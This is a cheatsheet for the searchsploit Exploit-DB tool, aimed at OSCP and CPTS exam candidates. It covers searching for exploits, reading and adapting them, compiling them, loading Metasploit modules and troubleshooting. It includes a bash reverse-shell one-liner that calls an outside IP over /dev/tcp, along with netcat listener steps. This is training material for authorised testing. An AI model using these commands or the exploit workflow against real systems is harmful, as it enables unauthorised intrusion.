# searchsploit — Cheatsheet

`searchsploit` searches a **local copy of Exploit-DB** (exploit-db.com), the public archive of exploits and proof-of-concept code. Because it's local, it works **without internet** — fine on an exam VPN.

The workflow: **version from Nmap/banner → search → read → copy → adapt → run**.

Related: [[enumeration]] (where versions come from) · [[nmap]] · [[shells]] (listeners) · [[linux]] / [[windows]] (kernel/public exploits = last resort) · [[metasploit]]

> **Exam status**
> 
> - **CPTS** — no restrictions on searchsploit or public exploits.
> - **OSCP** — searchsploit and running public exploit **scripts** by hand are fine. Exploits that are **Metasploit modules** (`.rb` files that start `class MetasploitModule`) count toward your **one Metasploit machine** — find a standalone version instead. Fully automated exploitation tools are banned.

---

## 1. Searching

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
searchsploit vsftpd 2.3.4                 # product + version (all words must match)
searchsploit apache 2.4                   # broader — version prefix matches too
searchsploit -t openssh 7                 # -t: search the TITLE only (fewer false hits)
searchsploit -e "WordPress 5.3"           # -e: exact phrase/order
searchsploit wordpress plugin --exclude="(PoC)|DoS"   # hide noise
searchsploit -w vsftpd 2.3.4              # show exploit-db.com URLs (to read online)
searchsploit --cve 2021-4034              # search by CVE (newer searchsploit versions)
searchsploit -u                           # update the local database (needs internet — do before the exam)
```

|Flag|Meaning|
|---|---|
|`-t`|Match the **title** only|
|`-e`|**Exact** match (word order matters)|
|`-s`|**Strict** version match (stops `1.1` from matching `1.10`)|
|`-c`|Case-sensitive|
|`--exclude="a\|b"`|Drop results whose title matches (pipe-separated)|
|`-w`|Print web URLs instead of local paths|
|`-j`|JSON output|
|`--nmap <file.xml>`|Search for **every** service in an Nmap XML file (`-oX`/`-oA` output)|

```bash
searchsploit --nmap services.xml          # one command for all -sV results
```

### Reading the results

|Part|Tells you|
|---|---|
|Title|Product, affected version(s), what it does|
|`remote` / `local` / `webapps` / `dos`|**remote** = over the network · **local** = privesc (needs a shell first) · **webapps** = web application · **dos** = crashes things (skip)|
|`.py` / `.rb` / `.c` / `.txt` …|Language — `.txt` is usually manual steps, not code|
|`(Metasploit)`|A Metasploit module — ⚠️ OSCP Metasploit limit|
|`(Authenticated)`|Needs valid credentials first|
|Number (`49757`)|The **EDB-ID** — use it with `-x` / `-m` / `-p`|

> **Versions are often written as ranges or with `<`:** `Apache 2.4.49 - Path Traversal`, `Sudo < 1.8.28`. Search wider (`apache 2.4`) and read the titles yourself.

> **No results? Search less.** `searchsploit "Apache Tomcat 9.0.31"` may find nothing while `searchsploit tomcat` shows the right exploit. Drop the patch number, then the minor version.

---

## 2. Look, Copy, Locate

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
searchsploit -x 49757        # eXamine: open it in a pager (q to quit) — READ FIRST
searchsploit -m 49757        # Mirror: copy it into your current folder
searchsploit -p 49757        # Path: full local path + the exploit-db URL
```

**Always `-m` (copy) before editing** — never edit the original under `/usr/share/exploitdb/`.

Work in a folder per target so you can find things later and show them in the report:

```bash
mkdir -p ~/targets/10.129.2.28/exploits && cd $_ && searchsploit -m 49757
```

---

## 3. Read the Exploit Before Running It

Public exploits are often written for one specific setup. Five minutes of reading saves hours of "it doesn't work" — and avoids crashing the target.

**Checklist:**

|Look for|Why|
|---|---|
|**The header comment**|Exploit title, **tested version**, OS, author, CVE, and often an example command|
|**Usage / help text**|`usage:`, `argparse`, `sys.argv`, `ARGV`, `print("Usage…")` — how to pass arguments|
|**Variables to edit**|Hard-coded `RHOST`, `LHOST`, `LPORT`, `url`, `target`, `username`, `password` near the top|
|**The payload**|What it actually runs on the target — often a placeholder (`id`, `calc.exe`, a reverse shell to the author's IP)|
|**Requirements**|Credentials? A specific path? A writable folder? A particular OS/architecture?|
|**Language version**|Python 2 vs 3 (see §5)|
|**What else it does**|Deletes files, adds users, crashes services? Is it a DoS?|

```bash
# ── ATTACKER MACHINE — fast ways to find the important lines ──
head -40 49757.py                                       # header + imports
grep -nE "argv|argparse|usage|Usage" 49757.py           # how it takes arguments
grep -nE "HOST|PORT|IP|url|target|payload|cmd" 49757.py # things you probably need to change
grep -nE "10\.|192\.168|127\.0\.0\.1" 49757.py          # hard-coded IPs to replace
```

> **If you can't explain what an exploit does, don't run it** — read it again, or find a better-documented one. On OSCP and CPTS you also have to explain it in the report.

---

## 4. Passing Arguments

Most exploits take arguments in one of three ways. Find out which from the reading in §3.

### A — Command-line arguments

```bash
python3 49757.py -h                       # many scripts print their own usage — try this first
python3 49757.py                          # no args often prints "Usage: …" too
python3 49757.py 10.129.2.28 21           # positional: order matters, as shown in the usage line
python3 exploit.py -u http://10.129.2.28 -c 'id'      # named flags
```

Reading the code:

|Code you see|Means|
|---|---|
|`sys.argv[1]`, `sys.argv[2]` (Python)|1st, 2nd argument after the script name|
|`ARGV[0]` (Ruby) · `$ARGV[0]` (Perl)|1st argument|
|`argv[1]` (C)|1st argument|
|`parser.add_argument('-t', '--target')`|Named flag `-t <value>`|
|`required=True`|You must give it|

### B — Variables inside the file

No arguments? Then edit the values near the top:

```python
RHOST = "192.168.1.10"     # ← target IP
LHOST = "192.168.1.5"      # ← YOUR VPN IP (ip a show tun0)
LPORT = 4444               # ← your listener port
```

### C — Interactive

Some scripts ask questions once running (`Enter target URL:`). Answer them.

> **Quoting.** Arguments with spaces or special characters need quotes: `-c 'bash -c "bash -i >& /dev/tcp/10.10.14.4/4444 0>&1"'`. Single quotes outside, double inside.

---

## 5. Running It — by Language

### Python

```bash
head -1 exploit.py                         # #!/usr/bin/python2 or python3?
python3 exploit.py <args>
python2 exploit.py <args>                  # if it's Python 2 (see below)
```

**Python 2 or 3?** Python 2 signs: `print "text"` (no brackets), `raw_input()`, `except Exception, e:`, `urllib2`. Running it with python3 gives `SyntaxError: Missing parentheses in call to 'print'`.

|Fix|How|
|---|---|
|Run with Python 2|`python2 exploit.py` (install `python2` if missing)|
|Port to Python 3|`print "x"` → `print("x")` · `raw_input` → `input` · `urllib2` → `urllib.request` · bytes vs strings (`.encode()`)|
|Missing module|`pip3 install <module>` (Kali: add `--break-system-packages`, or use a venv)|

```bash
# Clean venv for exploit dependencies
python3 -m venv ~/venv-exploit && source ~/venv-exploit/bin/activate
pip install requests pwntools
```

### Ruby / Perl / Bash / PHP

```bash
ruby exploit.rb <args>      # ⚠️ if it starts "class MetasploitModule", it's an MSF module, not a script → §6
perl exploit.pl <args>
bash exploit.sh <args>      # or: chmod +x exploit.sh && ./exploit.sh
php exploit.php <args>
```

### C — compile first

Read the header: it often contains the exact compile command (`// gcc exploit.c -o exploit -lpthread`). Use it.

```bash
# ── Linux target (local privesc) ──────────────────────────────
gcc exploit.c -o exploit                    # on the target, if gcc exists (which gcc)
gcc exploit.c -o exploit -static            # on YOUR box: -static avoids "GLIBC not found" on the target
gcc -m32 exploit.c -o exploit -static       # 32-bit target (needs: sudo apt install gcc-multilib)

# ── Windows target — cross-compile on Kali ────────────────────
sudo apt install mingw-w64
x86_64-w64-mingw32-gcc exploit.c -o exploit.exe          # 64-bit Windows
i686-w64-mingw32-gcc   exploit.c -o exploit.exe          # 32-bit Windows
x86_64-w64-mingw32-gcc exploit.c -o exploit.exe -lws2_32 # add -lws2_32 if it uses sockets (winsock)
```

> **Match the target's architecture.** `uname -m` (Linux: `x86_64` / `i686`) or `systeminfo` → _System Type_ (Windows). A 64-bit binary won't run on a 32-bit box.

Then move it to the target → [[file_transfers]].

### `.txt` exploits

Not code — written steps, an HTTP request to send, or a URL to visit. Follow them by hand (curl/Burp), and they often work best of all.

---

## 6. Exploit-DB → Metasploit (custom modules)

A `.rb` file that starts with `class MetasploitModule` can't be run with `ruby`. It has to be loaded **into** Metasploit. Many are already bundled (`search edb:<id>` in msfconsole); if not, add it yourself.

> ⚠️ **OSCP:** using it counts as your one Metasploit machine (see Exam status).

Metasploit loads extra modules from **`~/.msf4/modules/`**, laid out like its own tree (`exploits/`, `auxiliary/`, `post/` …).

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────

# Already bundled in MSF? Check first (inside msfconsole)
#   e.g. search edb:50064
search edb:<edb-id>

# Not bundled → copy the module out of Exploit-DB
#   e.g. searchsploit -m 50064        → ./50064.rb
searchsploit -m <edb-id>

# Make a folder for custom modules (once)
#   e.g. mkdir -p ~/.msf4/modules/exploits/custom
mkdir -p ~/.msf4/modules/exploits/<folder>

# Put the module in place
#   e.g. mv 50064.rb ~/.msf4/modules/exploits/custom/
mv <edb-id>.rb ~/.msf4/modules/exploits/<folder>/
```

```
# ── msfconsole ────────────────────────────────────────────────

# Pick up new modules without restarting
#   e.g. reload_all
reload_all

# Load it: folder under exploits/ + file name without .rb
#   e.g. use exploit/custom/50064
use exploit/<folder>/<edb-id>

# What it does, what it needs, what to set
#   e.g. info · show options · show payloads
info
show options
```

**Read the `.rb` before running it** (same rule as §3). The useful parts:

|Look for in the `.rb`|Tells you|
|---|---|
|`'Name'`, `'Description'`|What it exploits (e.g. file upload → RCE)|
|`register_options(...)`|The options you must set (`USERNAME`, `PASSWORD`, `TARGETURI` …) and their **defaults**|
|`include Msf::Exploit::Remote::HttpClient`|Adds `RHOSTS`, `RPORT`, `VHOST`, `SSL`|
|`'DefaultOptions' => {'PAYLOAD' => …}`|Default payload — `bind_tcp` = no LHOST needed (MSF connects to the target) · `reverse_tcp` = set LHOST|
|`def check`|If missing, `check` is "not supported" — normal|
|`'Privileged' => false`|You'll land as the service user, not root/SYSTEM|

> **Module not showing after `reload_all`?** Wrong folder (must be under `~/.msf4/modules/exploits/…`), or a Ruby error in the file — msfconsole prints load errors at startup; restart it and read them.

---

## 7. Before You Press Enter

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nc -lvnp 4444                  # 1. listener up, if the payload calls back
ip a show tun0                 # 2. LHOST is your VPN IP — not 127.0.0.1, not eth0
```

3. Replaced the payload with **your** command or reverse shell?
4. Tested something harmless first (`id`, `whoami`, `ping -c1 <your IP>` + `sudo tcpdump -i tun0 icmp`) to prove code execution before sending a big payload.
5. Kernel / memory-corruption exploit? Know it may **crash the box** — on an exam that means a revert and lost time.

---

## 8. When It Doesn't Work

|Symptom|Likely cause / fix|
|---|---|
|`SyntaxError: Missing parentheses in call to 'print'`|Python 2 script → `python2` or port it|
|`ModuleNotFoundError: No module named 'x'`|`pip install x` (in a venv)|
|`bad interpreter: /bin/bash^M` / weird `\r` errors|Windows line endings → `dos2unix exploit.sh` (or `sed -i 's/\r$//' exploit.sh`)|
|`SSL: CERTIFICATE_VERIFY_FAILED`|Self-signed cert → look for `verify=False` in the requests call, or use `http://`|
|Runs, prints "success", nothing happens|Wrong LHOST/LPORT, no listener, egress firewall (try port 443/80), or the payload doesn't suit the target OS|
|Works only as `id` but no reverse shell|Payload blocked or wrong tool on target → try a different reverse shell → [[shells]]|
|`GLIBC_2.xx not found`|Compiled against a newer libc → recompile `-static`, or compile on the target|
|`Exec format error`|Wrong architecture or OS|
|Connection refused / timeout|Wrong port, wrong path in the URL, service needs a vhost name (`/etc/hosts`)|

> **Still stuck after 20–30 minutes?** The service may not be vulnerable (patched, wrong version, different config). Go back to enumeration — a different exploit or a different service may be the intended path.

---

## 9. Other Sources

searchsploit is offline and fast, but not everything is in Exploit-DB.

|Source|Notes|
|---|---|
|`searchsploit -w` → exploit-db.com|Same exploits, plus the vulnerable app download for some entries|
|GitHub (`<CVE-ID> poc` / `<product> <version> exploit`)|Newer PoCs, often better maintained — **read them**; some are fake or malicious|
|Vendor advisories / NVD (`nvd.nist.gov`)|Exact affected versions and fixed versions|

> **Never run a random GitHub "exploit" without reading it.** Fake PoCs that attack the person running them exist. If it's obfuscated, base64-blobbed, or downloads something — skip it.

---

## Exam Tips (CPTS / OSCP)

- **`searchsploit` every version `-sV` gives you** — and every app/version you find on a web page. `--nmap services.xml` does them all at once.
- **Search broad, then narrow** — drop patch numbers if nothing comes up.
- **`-x` to read, `-m` to copy.** Never edit or run straight from `/usr/share/exploitdb/`.
- **Read the header first**: tested version, requirements and the example command are usually there.
- **Change LHOST/RHOST/payload, start the listener, prove execution with `id` before a reverse shell.**
- **OSCP: `(Metasploit)` / `class MetasploitModule` = your one Metasploit use.** Look for a `.py`/`.txt` version of the same exploit, or a GitHub port.
- **CPTS: MSF module not bundled?** `searchsploit -m` → `~/.msf4/modules/exploits/custom/` → `reload_all` (§6).
- **Note the EDB-ID / CVE and every change you made** — the report needs the source and the exact steps to reproduce.
- **Before the exam:** `searchsploit -u`, and make sure `python2`, `gcc-multilib` and `mingw-w64` are installed.